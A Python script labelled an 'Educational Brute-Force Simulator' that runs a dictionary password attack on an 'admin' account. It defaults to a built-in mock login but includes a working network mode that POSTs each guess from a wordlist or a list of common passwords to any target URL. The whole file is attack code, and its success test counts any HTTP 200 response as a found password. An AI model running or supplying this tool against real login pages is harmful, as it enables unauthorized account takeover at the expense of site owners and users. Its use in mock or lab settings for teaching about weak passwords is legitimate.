import time
import sys

# Try to import requests for network mode. 
try:
    import requests
except ImportError:
    requests = None

def mock_login_system(username, password):
    """
    MODE 1: INTERNAL MOCK
    """
    valid_users = {
        "admin": "password123",
        "user1": "securepass",
        "guest": "welcome"
    }
    if username in valid_users and valid_users[username] == password:
        return True
    return False

def network_login_system(target_url, username, password):
    """
    MODE 2: REAL NETWORK REQUEST
    """
    if not requests:
        print("[!] Error: 'requests' library not installed. Run 'pip install requests'")
        sys.exit(1)

    data = {'username': username, 'password': password}
    
    try:
        response = requests.post(target_url, data=data)
        if "Login Successful" in response.text or response.status_code == 200:
            return True
    except requests.exceptions.ConnectionError:
        print(f"[!] Connection failed to {target_url}")
        sys.exit(1)

    return False

def load_wordlist(filepath):
    """Loads passwords from a file."""
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            # FIX: Read the whole file and split by any whitespace (spaces or newlines)
            # This handles files where passwords are all on one line.
            content = f.read().split()
            return content
    except FileNotFoundError:
        print(f"[!] Warning: File '{filepath}' not found. Using default list.")
        return None

def dictionary_attack(target_user, target_url=None, wordlist_file=None):
    print(f"[*] Starting attack on user: {target_user}")
    
    passwords = []
    if wordlist_file:
        passwords = load_wordlist(wordlist_file)
    
    if not passwords:
        passwords = [
            "123456", "password", "12345678", "qwerty", "12345", 
            "welcome", "securepass", "admin", "password123", "letmein"
        ]

    attempts = 0
    start_time = time.time()

    print(f"[*] Loaded {len(passwords)} passwords.")
    
    # DEBUG: If we loaded very few passwords, print them to see what's wrong
    if len(passwords) < 5:
        print(f"[*] DEBUG: The list seems short. Here is what I found: {passwords}")

    for password in passwords:
        attempts += 1
        
        # print(f"[-] Trying: {password}") 

        success = False
        if target_url:
            success = network_login_system(target_url, target_user, password)
            time.sleep(0.05) 
        else:
            time.sleep(0.01) 
            success = mock_login_system(target_user, password)

        if success:
            end_time = time.time()
            print(f"\n[+] SUCCESS! Password found: '{password}'")
            print(f"[*] Time taken: {end_time - start_time:.2f} seconds")
            print(f"[*] Attempts: {attempts}")
            return password

    print(f"\n[-] FAILED. Password not found in list.")
    return None

if __name__ == "__main__":
    print("--- Educational Brute-Force Simulator ---")
    
    target_user = "admin"
    wordlist = "passwords.txt" 
    url = None 
    
    if url:
        print(f"[*] Mode: Network Attack -> {url}")
    else:
        print("[*] Mode: Internal Mock Simulation")

    dictionary_attack(target_user, target_url=url, wordlist_file=wordlist)